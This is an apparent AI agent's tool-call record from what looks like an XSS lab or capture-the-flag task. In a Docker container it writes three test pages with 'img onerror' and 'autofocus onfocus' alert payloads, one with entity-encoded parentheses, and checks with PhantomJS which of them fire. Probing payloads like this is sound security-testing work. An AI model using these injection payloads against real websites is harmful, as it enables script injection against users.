# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用最小页面区分 PhantomJS 是否解码数字实体、onerror 与 onfocus 是否触发 alert","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1,124","command":"docker exec c627181b3527 sh -c 'cd /python-docker; printf \"%s\" \"\u003chtml\u003e\u003cbody\u003e\u003cimg src=x onerror=\\\"alert(1)\\\"\u003e\u003c/body\u003e\u003c/html\u003e\" \u003e /tmp/t1.html; printf \"%s\" \"\u003chtml\u003e\u003cbody\u003e\u003cimg src=x onerror=\\\"alert\u0026#40;1\u0026#41;\\\"\u003e\u003c/body\u003e\u003c/html\u003e\" \u003e /tmp/t2.html; printf \"%s\" \"\u003chtml\u003e\u003cbody\u003e\u003cimg src=x autofocus onfocus=\\\"alert(1)\\\"\u003e\u003c/body\u003e\u003c/html\u003e\" \u003e /tmp/t3.html; for f in t1 t2 t3; do echo \"== $f\"; printf \"%s\\n\" \"file:///tmp/$f.html\" | QT_QPA_PLATFORM=phantom timeout 20 phantomjs check.js 2\u003e\u00261 | head -4; echo; done; rm -f /tmp/t1.html /tmp/t2.html /tmp/t3.html' 2\u003e\u00261 | head -40","timeout":90},"identifier":"probe_phantom_entities"}
```

